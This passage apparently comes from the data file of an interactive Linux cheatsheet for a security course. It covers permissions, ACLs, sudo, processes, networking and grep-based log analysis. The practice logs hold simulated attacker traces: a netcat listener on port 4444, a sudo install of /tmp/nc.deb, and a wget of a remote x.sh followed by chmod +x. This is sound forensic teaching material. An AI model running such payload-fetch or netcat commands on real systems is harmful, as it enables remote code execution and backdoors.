-rw-rw-r-- 1 student student 35 Dec  1 09:00 report.txt
-rwx------ 1 student student 28 Dec  1 09:00 script.sh
-rw-r--r-- 1 student student 39 Dec  1 09:00 tool`,
        note: 'Drop the first character, then read in threes. `script.sh` is `rwx` `---` `---`: only the owner can do anything.',
      },
      {
        title: 'Letters and numbers side by side',
        code: `stat -c '%A %a %n' *`,
        cwd: '~/perms',
        out: `-rw-r--r-- 644 deploy.sh
-rw-r--r-- 644 document.txt
-rw-r--r-- 644 notes.txt
drwxr-xr-x 755 project
-rw-rw-r-- 664 report.txt
-rwx------ 700 script.sh
-rw-r--r-- 644 tool`,
        note: '`rw-` = 4+2+0 = 6, `r--` = 4, `rwx` = 7, `---` = 0. The leading `d` or `-` never adds a digit.',
      },
      {
        title: 'Why /etc/shadow is 640',
        code: `ls -l /etc/shadow
stat -c '%a' /etc/shadow`,
        out: `-rw-r----- 1 root shadow 1289 Dec  1 09:00 /etc/shadow
640`,
        note: 'Root reads and writes, the `shadow` group reads, everyone else gets nothing: password hashes stay locked away.',
      },
      {
        title: 'A number replaces all nine bits',
        code: `stat -c '%A %a %n' report.txt
chmod 744 report.txt
stat -c '%A %a %n' report.txt`,
        cwd: '~/perms',
        out: `-rw-rw-r-- 664 report.txt
-rwxr--r-- 744 report.txt`,
        note: 'Owner `rwx` = 7, group `r--` = 4, others `r--` = 4. The group lost its `w`, because a number sets everything.',
      },
      {
        title: 'A symbol changes one bit',
        code: `chmod u+x deploy.sh
stat -c '%A %a %n' deploy.sh
./deploy.sh`,
        cwd: '~/perms',
        out: `-rwxr--r-- 744 deploy.sh
deployed`,
        note: '`u+x` added execute for the owner and left group and others as they were.',
      },
      {
        title: 'Several classes in one go',
        code: `chmod g-w,o-r report.txt
chmod a=r document.txt
stat -c '%A %a %n' report.txt document.txt`,
        cwd: '~/perms',
        out: `-rwxr----- 740 report.txt
-r--r--r-- 444 document.txt`,
        note: '`a=r` sets read-only for all three classes and clears every `w` and `x`.',
      },
      {
        title: 'From a number to letters',
        code: `chmod 777 notes.txt
stat -c '%A %a %n' notes.txt
chmod 755 notes.txt
stat -c '%A %a %n' notes.txt`,
        cwd: '~/perms',
        out: `-rwxrwxrwx 777 notes.txt
-rwxr-xr-x 755 notes.txt`,
        note: 'They start the same. Only `777` gives the group and others `w`: compare digit by digit.',
      },
      {
        title: 'chmod -R reaches every file',
        code: `find project -printf '%m %p\\n' | sort -k2
chmod -R 755 project
find project -printf '%m %p\\n' | sort -k2`,
        cwd: '~/perms',
        out: `755 project
700 project/configs
644 project/configs/app.conf
600 project/configs/db.conf
750 project/scripts
644 project/scripts/run.sh
755 project/scripts/setup.sh
755 project
755 project/configs
755 project/configs/app.conf
755 project/configs/db.conf
755 project/scripts
755 project/scripts/run.sh
755 project/scripts/setup.sh`,
        note: 'Every item now matches, but the `.conf` files became executable and `db.conf` became readable by everyone.',
      },
      {
        title: 'What a new file gets',
        code: `umask
touch new.txt
mkdir newdir
stat -c '%A %a %n' new.txt newdir`,
        cwd: '~/perms',
        out: `0022
-rw-r--r-- 644 new.txt
drwxr-xr-x 755 newdir`,
        note: 'Files start from 666 and folders from 777, then the umask takes bits away. The course’s Kali machine shows 664, which is a umask of 0002.',
      },
      {
        title: 'Did it work? Read $?',
        code: `ls /etc/hostname; echo $?
ls /nosuchfile; echo $?`,
        out: `/etc/hostname
0
ls: cannot access '/nosuchfile': No such file or directory
2`,
        note: '`0` means success. Anything else is an error. Check it right away: the next command replaces it.',
      },
      {
        title: 'Extract, mark executable, run',
        code: `unzip RunMe.zip
./RunMe
ls -l RunMe
chmod +x RunMe
ls -l RunMe
./RunMe`,
        cwd: '~',
        out: `Archive:  RunMe.zip
  inflating: RunMe                   
-bash: ./RunMe: Permission denied
-rw-r--r-- 1 student student 266 Dec  1 09:00 RunMe
-rwxr-xr-x 1 student student 266 Dec  1 09:00 RunMe
RunMe started as user: student
Tip: some programs need root. Try: sudo ./RunMe`,
        note: 'No `x`, no run. `chmod +x` with no class means `a+x`, minus what the umask blocks.',
      },
    ],
    traps: [
      'The first character is the type (`-` file, `d` folder), not a permission. Count the nine letters after it in threes.',
      'A dash still counts as a position worth 0: `-wx` is 0+2+1 = 3.',
      '`chmod 755` replaces all nine bits; `chmod u+x` changes one. Use the number when you know the target.',
      '`777` and `755` look alike at a glance. Check the group and others digits one at a time.',
      '`chmod -R 755` makes every file executable, documents included. Look inside first: there is no undo.',
      '`x` on a folder means “may enter”. With `r` but no `x` you see the names but can’t open anything.',
      'A program that says `Permission denied` may just be missing its `x` bit: check `ls -l`.',
      'Typing `RunMe` without `./` gives “command not found”, or runs a different program with the same name.',
    ],
  },

  // ---------------------------------------------------------------- 11
  {
    id: 'special',
    explainer: 'scene-10',
    num: '11',
    label: 'Special bits and ACLs',
    group: 'system',
    icon: 'M8 6h13M8 12h13M8 18h13M3 6h.01M3 12h.01M3 18h.01',
    title: 'Special bits and access control lists',
    lead: 'A fourth digit in front of the mode adds special behaviour: the sticky bit (1) protects files in shared folders, SUID (4) runs a program as its owner. ACLs add extra named users and groups on top of owner, group and others.',
    ref: [
      ['chmod 1775 dir  /  chmod +t dir', 'Sticky bit: only a file’s owner may delete it here (like /tmp)'],
      ['drwxrwxr-t', 't in the others’ x spot = sticky bit'],
      ['chmod 4750 file  /  chmod u+s file', 'SUID: the program runs as its owner, whoever starts it'],
      ['-rwsr-x---', 's in the owner’s x spot = SUID'],
      ['find / -perm -4000 2>/dev/null', 'Every file with SUID set'],
      ['getfacl file', 'Owner, named users, group, named groups, mask, others'],
      ['setfacl -m u:bob:r-- file', 'Give the user bob his own r-- entry'],
      ['setfacl -m g:analysts:r-x file', 'Give the group analysts its own r-x entry'],
      ['setfacl -R -m g:analysts:r-x dir', 'The same entry on the folder and everything in it now'],
      ['setfacl -d -m g:analysts:rwx dir', 'Default ACL: files made in dir later get the entry too'],
      ['getfacl -d dir', 'Only the default ACL'],
      ['mask::r--', 'Ceiling for named entries and the group: rwx under it means r--'],
      ['setfacl -x u:bob file  /  setfacl -b file', 'Remove one entry / every ACL entry'],
      ['-rw-r-----+', 'A + after the mode in ls -l: this file has an ACL'],
    ],
    examples: [
      {
        title: 'The sticky bit on /tmp',
        code: `stat -c '%A %a %n' /tmp`,
        out: `drwxrwxrwt 1777 /tmp`,
        note: 'Everyone may write in /tmp, but the `t` means you can only delete your own files.',
      },
      {
        title: 'A sticky team folder',
        code: `mkdir team
chmod 1775 team
stat -c '%A %a %n' team`,
        cwd: '~/perms',
        out: `drwxrwxr-t 1775 team`,
        note: 'The `1` in front is the sticky bit; `775` is the usual owner, group and others part.',
      },
      {
        title: 'Add SUID to a program',
        code: `chmod 750 tool
chmod u+s tool
ls -l tool`,
        cwd: '~/perms',
        out: `-rwsr-x--- 1 student student 39 Dec  1 09:00 tool`,
        note: 'The owner’s `rwx` became `rws`. `chmod 4750 tool` does the same in one step.',
      },
      {
        title: 'Find SUID programs',
        code: `find /usr /bin /sbin -type f -perm -4000 2>/dev/null`,
        out: `/usr/bin/chage
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/expiry
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/sudo
/usr/sbin/suexec
/bin/bbsuid
/bin/mount
/bin/su
/bin/umount`,
        note: '`passwd`, `su` and `sudo` need root to do their job for ordinary users, so they carry SUID. Attackers and administrators both check this list.',
      },
      {
        title: 'Read a file’s ACL',
        code: `ls -l report.txt
getfacl report.txt`,
        cwd: '~/shared',
        out: `-rw-r----- 1 student student 67 Dec  1 09:00 report.txt
# file: report.txt
# owner: student
# group: student
user::rw-
group::r--
other::---`,
        note: 'No named entries yet: `user::`, `group::` and `other::` are the normal three triads.',
      },
      {
        title: 'Outside the group, bob gets nothing',
        code: `su bob -c 'cat ~student/shared/report.txt'`,
        cwd: '~/shared',
        passwords: ['bob'],
        out: `Password: 
cat: /home/student/shared/report.txt: Permission denied`,
        note: 'bob is not the owner and not in the group, so he falls into others: `---`.',
      },
      {
        title: 'Give one user access',
        code: `setfacl -m u:bob:r-- report.txt
getfacl report.txt
su bob -c 'cat ~student/shared/report.txt'`,
        cwd: '~/shared',
        passwords: ['bob'],
        out: `# file: report.txt
# owner: student
# group: student
user::rw-
user:bob:r--
group::r--
mask::r--
other::---
Password: 
Q4 incident report
3 failed logins from 10.0.4.15, account locked.`,
        note: 'A named entry for bob, nothing else changed. `ls -l` now shows `-rw-r-----+`.',
      },
      {
        title: 'The mask caps named entries',
        code: `setfacl -m u:bob:rwx report.txt
setfacl -m m::r-- report.txt
getfacl report.txt`,
        cwd: '~/shared',
        out: `# file: report.txt
# owner: student
# group: student
user::rw-
user:bob:rwx			#effective:r--
group::r--
mask::r--
other::---`,
        note: 'bob’s line says `rwx` (7), but the mask lets only `r--` (4) through. Read both lines before you answer.',
      },
      {
        title: 'One group entry for a whole folder',
        code: `setfacl -R -m g:analysts:r-x project
getfacl project/docs/readme.md
su diana -c 'cat ~student/shared/project/docs/readme.md'`,
        cwd: '~/shared',
        passwords: ['diana'],
        out: `# file: project/docs/readme.md
# owner: student
# group: student
user::rw-
group::r--
group:analysts:r-x
mask::r-x
other::---
Password: 
Project notes: ask student for access.`,
        note: 'diana is in analysts. `-R` put the entry on every folder and file that existed when it ran.',
      },
      {
        title: 'New files need a default ACL',
        code: `getfacl -d team
setfacl -d -m g:analysts:rwx team
touch team/plan.txt
getfacl team/plan.txt`,
        cwd: '~/shared',
        out: `# file: team
# owner: student
# group: student
# file: team/plan.txt
# owner: student
# group: student
user::rw-
group::rwx			#effective:rw-
group:analysts:rwx		#effective:rw-
mask::rw-
other::r--`,
        note: 'The first three lines are `getfacl -d team`: a header and no entries, so nothing to inherit yet. After `setfacl -d`, new files copy the entry, capped by the mask.',
      },
    ],
    traps: [
      '`ls -l` only shows a `+` for an ACL. Run `getfacl` to see who else has access.',
      'Check the mask: `user:bob:rwx` under `mask::r--` means bob can only read.',
      '`setfacl -R` only reaches files that exist now. Files made later need a default ACL (`setfacl -d`).',
      'Named entries read like any triad: `rw-` = 6, `r-x` = 5. `user::` and `other::` are the owner and others, not named entries.',
      'Linux ignores SUID on shell scripts. `ls -l` still shows the `s`, and `find -perm -4000` still lists them.',
      'A capital `S` or `T` means the special bit is set but the `x` under it is not.',
      'In the sandbox, ACLs only work inside `~/shared`: the main disk can’t store them.',
    ],
  },

  // ---------------------------------------------------------------- 12
  {
    id: 'sudo',
    explainer: 'scene-2',
    num: '12',
    label: 'sudo and su',
    group: 'system',
    icon: 'M12 3l8 3v6c0 5-3.5 8-8 9-4.5-1-8-4-8-9V6l8-3Z',
    title: 'sudo and su',
    lead: '`sudo` runs one command as root and asks for your own password. `su` switches your whole session to another account and asks for that account’s password.',
    ref: [
      ['sudo command', 'One command as root. Asks for YOUR password'],
      ['sudo -i  /  sudo su', 'A root shell until `exit`. Asks for YOUR password'],
      ['su', 'Become root. Asks for ROOT’s password'],
      ['su diana', 'Become diana, stay in the same folder'],
      ['su - diana', 'Log in as diana: her home folder and settings'],
      ["su bob -c 'command'", 'Run one command as bob, then come straight back'],
      ['exit', 'Leave the switched session'],
      ['su -s /bin/ash nobody -c \'whoami\'', 'Run one command as an account that has no login shell'],
      ['passwd', 'Change your own password'],
    ],
    examples: [
      {
        title: 'Run it as root',
        code: `unzip -oq RunMe.zip && chmod +x RunMe
sudo ./RunMe`,
        cwd: '~',
        out: `[sudo] password for student: 
RunMe started as user: root
Running with root privileges.`,
        note: 'The first line repeats section 10 quietly. sudo asks for your own password (`student`).',
      },
      {
        title: 'su vs su -',
        code: `su diana
pwd
exit
su - diana
pwd
exit`,
        cwd: '~',
        passwords: ['diana', 'diana'],
        out: `Password: 
/home/student
exit
Password: 
/home/diana
logout`,
        note: 'Both ask for diana’s password (`diana`). Only `su -` lands in her home folder.',
      },
      {
        title: 'An account that refuses logins',
        code: `sudo su nobody
sudo su -s /bin/ash nobody -c 'whoami'`,
        out: `This account is currently not available.
nobody`,
        note: 'nobody’s shell is /sbin/nologin. `-s` picks a shell for one command.',
      },
    ],
    traps: [
      '`sudo` and `sudo su` ask for your password; `su` and `su - user` ask for the target account’s password.',
      'Leave root shells with `exit` as soon as you are done.',
    ],
  },

  // ---------------------------------------------------------------- 13
  {
    id: 'software',
    num: '13',
    label: 'Installing software',
    group: 'system',
    icon: 'M12 3v12M7 10l5 5 5-5M4 21h16',
    title: 'Installing and locating software',
    lead: 'A package manager downloads programs and everything they need. Kali uses `apt`; this sandbox runs Alpine, which uses `apk`. `which` shows where a command lives.',
    ref: [
      ['sudo apt update', 'Kali: refresh the list of available packages'],
      ['sudo apt upgrade', 'Kali: install newer versions of what you have'],
      ['sudo apt-get install cmatrix', 'Kali: install a package'],
      ['sudo apk update', 'Sandbox (Alpine): refresh the list'],
      ['sudo apk add cmatrix', 'Sandbox (Alpine): install a package'],
      ['which ls', 'Full path of the program that runs when you type `ls`'],
      ['echo $PATH', 'The folders the shell searches, in order'],
      ['wget URL', 'Download a file into this folder. With no file name in the URL, you get `index.html`'],
      ['curl -O URL', 'The same with curl (without -O it prints to the screen)'],
      ['unzip file.zip', 'Extract an archive'],
      ['cmatrix -b', 'The demo program from the course (`q` quits)'],
    ],
    examples: [
      {
        title: 'Where does a command live?',
        code: `which ls
which bash
which cmatrix`,
        out: `/bin/ls
/bin/bash
/usr/bin/cmatrix`,
      },
      {
        title: 'The search path',
        code: `echo $PATH`,
        out: `/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`,
        note: 'The shell checks these folders left to right. The first match wins.',
      },
      {
        title: 'apt in the sandbox',
        code: `apt-get install cmatrix`,
        out: `apt-get: this sandbox runs Alpine Linux, which uses apk instead of apt.
Use: sudo apk add cmatrix      (install a package)`,
        note: 'cmatrix is already installed here, so you can run it straight away.',
      },
      {
        title: 'Run the installed program',
        code: `cmatrix -b`,
        check: false,
        out: `(green characters rain down the screen; press q to quit)`,
      },
      {
        title: 'Download a file',
        code: `cd ~/Downloads
wget http://alexpanmksg.github.io/LX-Cheatsheet/lab/auth.log
ls -l`,
        check: false,
        out: `--2026-12-17 06:28:15--  http://alexpanmksg.github.io/LX-Cheatsheet/lab/auth.log
Resolving alexpanmksg.github.io (alexpanmksg.github.io)... 192.168.87.1
Connecting to alexpanmksg.github.io (alexpanmksg.github.io)|192.168.87.1|:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: unspecified [text/plain]
Saving to: 'auth.log'

auth.log                [ <=>                ] 536.21K  1.72MB/s    in 0.3s

2026-12-17 06:28:15 (1.72 MB/s) - 'auth.log' saved [549080]

total 544
-rw-r--r-- 1 student student 549080 Dec 17 06:28 auth.log
-rw------- 1 student student    399 Dec  1 09:00 id_grace`,
        note: 'The sandbox can only download files this site hosts (the browser blocks the rest). The 192.168.87.1 address is v86’s virtual router.',
      },
    ],
    traps: [
      'Run `update` before `upgrade` or `install`, or you work from an old package list.',
      'Installing needs root: put `sudo` in front.',
      '`which` only searches the folders in `$PATH`. A program elsewhere won’t be found.',
      'In the sandbox, `apk add` needs the internet, which the browser doesn’t give it. The course tools are preinstalled.',
    ],
  },

  // ---------------------------------------------------------------- 14
  {
    id: 'processes',
    num: '14',
    label: 'Processes',
    group: 'system',
    icon: 'M3 12h4l3-8 4 16 3-8h4',
    title: 'Uptime and processes',
    lead: 'Every running program is a process with a number, its PID. `ps aux` lists them all; `kill` stops one by PID.',
    ref: [
      ['uptime', 'Clock, time since boot, users, load average'],
      ['load average: 0.17, 0.12, 0.06', 'Waiting work over the last 1, 5 and 15 minutes'],
      ['ps', 'Processes in this terminal only'],
      ['ps aux', 'Every process on the system'],
      ['USER  PID  %CPU  %MEM  COMMAND', 'The ps aux columns you read most'],
      ['kill 1057', 'Ask process 1057 to stop'],
      ['kill -9 1057', 'Force it to stop'],
      ['ps aux | grep name', 'Find the line for one program'],
    ],
    examples: [
      {
        title: 'How long has it been up?',
        code: `uptime`,
        check: false,
        out: ` 10:47:12 up 3 min,  0 users,  load average: 0.31, 0.11, 0.03`,
        note: 'Your numbers will differ. Read it left to right: time, up for, users, load.',
      },
      {
        title: 'Every process',
        code: `ps aux`,
        check: false,
        out: `USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.3   1676   920 ?        Ss   10:44   0:00 /sbin/init
root         2  0.0  0.0      0     0 ?        S    10:44   0:00 [kthreadd]
...
root      2231  0.0  0.2   1680   700 ?        S    10:44   0:00 nc -lk -p 4444 -e /bin/cat
student   2420  0.0  1.0   4304  2780 ttyS0    S    10:44   0:00 -bash
student   2468  0.0  0.6   3080  1656 ttyS0    R+   10:47   0:00 ps aux`,
      },
      {
        title: 'Kill it and watch it come back',
        code: `ps aux | grep 'nc -lk'
sudo kill $(pgrep -f 'nc -lk')
sleep 2
ps aux | grep 'nc -lk'`,
        check: false,
        out: `root      2231  0.0  0.2   1680   700 ?        S    10:44   0:00 nc -lk -p 4444 -e /bin/cat
student   2490  0.0  0.2   1676   612 ttyS0    S+   10:48   0:00 grep nc -lk
[sudo] password for student:
root      2502  0.0  0.2   1680   700 ?        S    10:48   0:00 nc -lk -p 4444 -e /bin/cat
student   2508  0.0  0.2   1676   612 ttyS0    S+   10:48   0:00 grep nc -lk`,
        note: '`$(pgrep …)` fills in the PID for you. Same COMMAND, new PID: a supervisor restarted it.',
      },
    ],
    traps: [
      '`kill` takes a PID, not a program name.',
      'Same COMMAND with a new PID after a kill means it was restarted, not that the kill failed.',
      'Two rows can show the same program. Only the PID picks out exactly one.',
      'The `grep` line in `ps aux | grep x` is your search itself, not the program.',
    ],
  },

  // ---------------------------------------------------------------- 15
  {
    id: 'network',
    num: '15',
    label: 'Networking',
    group: 'system',
    icon: 'M12 3v6M5 15v-3h14v3M3 15h4v6H3zM10 15h4v6h-4zM17 15h4v6h-4z',
    title: 'Networking commands',
    lead: 'Find this machine’s address, its gateway to other networks, who it’s talking to, and who logged in before you.',
    ref: [
      ['ip a', 'Every interface and its addresses (modern)'],
      ['ifconfig', 'The same, older tool'],
      ['hostname -I', 'Just the IP addresses'],
      ['route', 'Routing table: the `default` row is the gateway'],
      ['netstat -antp', 'All sockets, numeric, TCP, with the owning process'],
      ['ESTABLISHED / LISTEN', 'Talking now / waiting for connections'],
      ['arp', 'IP → MAC addresses this machine has learned'],
      ['last', 'Login history: user, terminal, from where, when'],
      ['10.x  172.16–31.x  192.168.x', 'Private ranges, never routed on the internet'],
      ['52:54:00:12:34:56', 'MAC address: 6 hex pairs with colons'],
    ],
    examples: [
      {
        title: 'This machine’s address',
        code: `ip a`,
        out: `1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host proto kernel_lo 
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 00:22:15:68:d6:37 brd ff:ff:ff:ff:ff:ff
    inet 192.168.86.100/24 scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::222:15ff:fe68:d637/64 scope link proto kernel_ll 
       valid_lft forever preferred_lft forever`,
        note: '`lo` is loopback. `eth0` has the real address on the `inet` line and the MAC on `link/ether`.',
      },
      {
        title: 'The older tool',
        code: `ifconfig eth0`,
        check: false,
        out: `eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.86.100  netmask 255.255.255.0  broadcast 0.0.0.0
        inet6 fe80::222:15ff:fef8:1e8b  prefixlen 64  scopeid 0x20<link>
        ether 00:22:15:f8:1e:8b  txqueuelen 1000  (Ethernet)
        RX packets 2  bytes 638 (638.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 11  bytes 1410 (1.3 KiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0`,
      },
      {
        title: 'Just the IP',
        code: `hostname -I`,
        out: `192.168.86.100 `,
      },
      {
        title: 'The default gateway',
        code: `route -n`,
        out: `Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref    Use Iface
0.0.0.0         192.168.86.1    0.0.0.0         UG    202    0        0 eth0
192.168.86.0    0.0.0.0         255.255.255.0   U     0      0        0 eth0`,
        note: 'The `0.0.0.0` destination row is the default route; its Gateway is the router.',
      },
      {
        title: 'The gateway’s MAC address',
        code: `ping -c 1 192.168.86.1 > /dev/null
arp -n`,
        out: `Address                  HWtype  HWaddress           Flags Mask            Iface
192.168.86.1             ether   52:54:00:01:02:03   C                     eth0`,
        note: 'The ARP table only fills up after traffic: one ping to the gateway (its output thrown away with `> /dev/null`) makes this machine learn its MAC.',
      },
      {
        title: 'What is this machine talking to?',
        code: `sudo netstat -antp`,
        check: false,
        out: `[sudo] password for student: 
Sorry, try again.
[sudo] password for student: 
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 127.0.0.1:41355         127.0.0.1:4444          CLOSE_WAIT  1577/nc             
tcp6       0      0 127.0.0.1:4444          127.0.0.1:41355         FIN_WAIT2   1542/nc             `,
        note: 'Port 4444 is listening, and one ESTABLISHED connection to it is open from this same machine.',
      },
      {
        title: 'Who logged in, from where?',
        code: `last`,
        out: `tc       tty1                          Mon Dec  7 07:45 - 08:05  (00:20)
grace    pts/0        192.168.86.23    Sun Dec  6 10:00 - 12:15  (02:14)
student  pts/1        175.126.176.21   Sat Dec  5 03:22 - 03:40  (00:17)
bob      pts/2        192.168.86.51    Fri Dec  4 22:41 - 23:59  (01:18)
student  pts/0        10.0.4.15        Fri Dec  4 08:30 - 09:01  (00:30)
diana    pts/1        192.168.86.40    Thu Dec  3 14:05 - 14:48  (00:43)
student  pts/0        192.168.86.23    Thu Dec  3 09:12 - 11:02  (01:49)
reboot   system boot  6.6.71-0-virt    Tue Dec  1 06:00   still running

wtmp begins Tue Dec  1 06:00:00 2026`,
        note: 'Match the user and the date, then read across to the address.',
      },
      {
        title: 'ip only knows its own subcommands',
        code: `ip addrs`,
        out: `Object "addrs" is unknown, try "ip help".`,
      },
    ],
    traps: [
      'ARP only holds local machines. A public IP address never appears in `arp`.',
      'If `ifconfig` is missing, the system only has `ip`: run `ip a`.',
      'Read every column of a `last` row. One user can log in from several addresses.',
      'Without `-p` (and root), netstat can’t show which program owns a socket.',
    ],
  },

  // ---------------------------------------------------------------- 16
  {
    id: 'logs',
    num: '16',
    label: 'Logs and pipes',
    group: 'text',
    icon: 'M4 5h16M4 10h16M4 15h10M4 20h7',
    title: 'Log files and pipes',
    lead: 'A log has one event per line. A pipe `|` sends one command’s output into the next, so small tools combine into answers. The practice logs are in `~/logs`.',
    ref: [
      ['cmd1 | cmd2', 'Pipe: cmd1’s output becomes cmd2’s input'],
      ['wget URL', 'Download a log to this folder'],
      ['curl -O URL', 'The same; plain `curl URL` prints it to the screen'],
      ['cat -n auth.log', 'Number the lines (one line = one event)'],
      ['Mar 15 08:12:41 server01 sshd[2211]: …', 'timestamp · hostname · process[PID]: · message'],
      ['Failed password for root from IP', 'A real account, wrong password'],
      ['Invalid user test from IP', 'The account doesn’t exist'],
      ['Accepted password for profile1 from IP', 'A successful login'],
      ['sudo: ubuntu : TTY=… ; PWD=… ; USER=root ; COMMAND=…', 'Who ran sudo, from which folder, as whom, which command'],
    ],
    examples: [
      {
        title: 'The first events, numbered',
        code: `cat -n auth.log | head -n 4`,
        cwd: '~/logs',
        out: `     1	Mar 15 00:17:01 server01 CRON[18732]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
     2	Mar 15 00:17:02 server01 CRON[18732]: pam_unix(cron:session): session closed for user root
     3	Mar 15 01:17:01 server01 CRON[18740]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
     4	Mar 15 01:17:02 server01 CRON[18740]: pam_unix(cron:session): session closed for user root`,
        note: '`| head -n 4` keeps only the first 4 lines: the log has thousands.',
      },
      {
        title: 'The three SSH event types',
        code: `grep 'baduser' auth.log | head -n 3
grep 'port 50812' auth.log`,
        cwd: '~/logs',
        out: `Mar 16 07:02:19 server01 sshd[2640]: Invalid user baduser from 175.126.176.21 port 42418
Mar 16 07:02:21 server01 sshd[2640]: Failed password for invalid user baduser from 175.126.176.21 port 42418 ssh2
Mar 16 07:02:22 server01 sshd[2640]: Connection closed by invalid user baduser 175.126.176.21 port 42418 [preauth]
Mar 17 09:16:26 server01 sshd[4648]: Failed password for backup from 175.126.176.21 port 50812 ssh2
Mar 19 03:22:17 server01 sshd[31337]: Accepted password for profile1 from 175.126.176.21 port 50812 ssh2`,
        note: 'Invalid user → failed password for an invalid user → connection closed. Then one accepted login from an attacker’s IP.',
      },
      {
        title: 'Read a sudo line',
        code: `grep 'nc.deb' auth2.log`,
        cwd: '~/logs',
        out: `Apr 20 02:16:11 webserver01 sudo:   www-data : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/dpkg -i /tmp/nc.deb`,
        note: 'www-data ran it, from /tmp, as root: `dpkg -i /tmp/nc.deb`.',
      },
      {
        title: 'Download the log yourself',
        code: `cd ~/Downloads
curl -O http://alexpanmksg.github.io/LX-Cheatsheet/lab/auth.log
wc -l auth.log`,
        check: false,
        out: `  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  539k  100  539k    0     0   412k      0  0:00:01  0:00:01 --:--:--  412k
5415 auth.log`,
      },
    ],
    traps: [
      '“invalid user” lines have two extra words, so the IP sits in a different field than on other lines.',
      '`PWD=` is where the command was run from, not where its files ended up.',
      'A log only grows: the line count is the number of events recorded.',
    ],
  },

  // ---------------------------------------------------------------- 17
  {
    id: 'grep',
    num: '17',
    label: 'Searching with grep',
    group: 'text',
    icon: 'M11 18a7 7 0 1 0 0-14 7 7 0 0 0 0 14ZM21 21l-5-5',
    title: 'Searching with grep',
    lead: '`grep` prints only the lines that contain a pattern. Flags change how it matches, and chaining greps narrows the result further.',
    ref: [
      ["grep 'Failed' auth.log", 'Lines containing Failed'],
      ["grep '175\\.126\\.176\\.21' auth.log", 'Escape dots: an unescaped `.` matches any character'],
      ["grep -i 'failed' auth.log", 'Ignore case'],
      ["grep -n 'Failed' auth.log", 'Show each match’s line number'],
      ["grep -c 'Failed' auth.log", 'Count matching lines'],
      ["grep -v 'Failed' auth.log", 'Invert: lines that do NOT match'],
      ["grep -r 'fail' /var/log/", 'Search every file under a folder'],
      ["grep 'A' f | grep 'B'", 'Both A and B (AND)'],
      ["grep '^Apr 19' auth2.log", '`^` = at the start of the line'],
    ],
    examples: [
      {
        title: 'Lines that contain a phrase',
        code: `grep 'Accepted password for admin' auth.log`,
        cwd: '~/logs',
        out: `Mar 15 07:45:11 server01 sshd[18636]: Accepted password for admin from 10.0.4.15 port 59938 ssh2
Mar 16 08:53:10 server01 sshd[18652]: Accepted password for admin from 10.0.4.15 port 55790 ssh2
Mar 17 08:03:01 server01 sshd[18668]: Accepted password for admin from 10.0.4.15 port 53412 ssh2
Mar 18 10:36:14 server01 sshd[18687]: Accepted password for admin from 10.0.4.15 port 57449 ssh2
Mar 19 07:30:32 server01 sshd[18705]: Accepted password for admin from 10.0.4.15 port 41420 ssh2
Mar 20 09:57:06 server01 sshd[18721]: Accepted password for admin from 10.0.4.15 port 52469 ssh2
Mar 21 09:51:28 server01 sshd[18731]: Accepted password for admin from 10.0.4.15 port 55642 ssh2`,
      },
      {
        title: 'The dot trap',
        code: `grep -c '39.80' auth.log
grep -c '39\\.80' auth.log`,
        cwd: '~/logs',
        out: `24
18`,
        note: 'Unescaped, `.` also matches ports like 39180. Escaped, only the IP 92.118.39.80 matches.',
      },
      {
        title: 'Case matters, unless you say -i',
        code: `grep -c 'failed' auth.log
grep -ic 'failed' auth.log`,
        cwd: '~/logs',
        out: `0
3276`,
        note: 'No match prints 0, not an error. That silence is easy to miss.',
      },
      {
        title: 'Where in the file?',
        code: `grep -n 'port 50812' auth.log`,
        cwd: '~/logs',
        out: `1272:Mar 17 09:16:26 server01 sshd[4648]: Failed password for backup from 175.126.176.21 port 50812 ssh2
4152:Mar 19 03:22:17 server01 sshd[31337]: Accepted password for profile1 from 175.126.176.21 port 50812 ssh2`,
      },
      {
        title: 'Search a whole folder',
        code: `grep -r 'nc.deb' /var/log/`,
        out: `grep: /var/log/apache2: Permission denied
/var/log/archive/auth2.log:Apr 20 02:16:11 webserver01 sudo:   www-data : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/dpkg -i /tmp/nc.deb
grep: /var/log/samba/cores: Permission denied
grep: /var/log/sudo.log: Permission denied
grep: /var/log/dmesg: Permission denied
grep: /var/log/messages: Permission denied
grep: /var/log/auth.log: Permission denied`,
        note: 'Each match starts with its file name. Files you can’t read are reported, not searched.',
      },
      {
        title: 'Exclude, then AND',
        code: `grep -v 'CRON' auth2.log | grep -v 'pam_unix' | grep -c 'USER=root'
grep 'Failed' auth.log | grep 'root' | wc -l`,
        cwd: '~/logs',
        out: `311
854`,
      },
      {
        title: 'Pin the date to the start',
        code: `grep '^Apr 20' auth2.log | grep 'PWD=/tmp'`,
        cwd: '~/logs',
        out: `Apr 20 02:14:09 webserver01 sudo:   www-data : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget http://45.148.10.62/x.sh
Apr 20 02:14:40 webserver01 sudo:   www-data : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/chmod +x x.sh
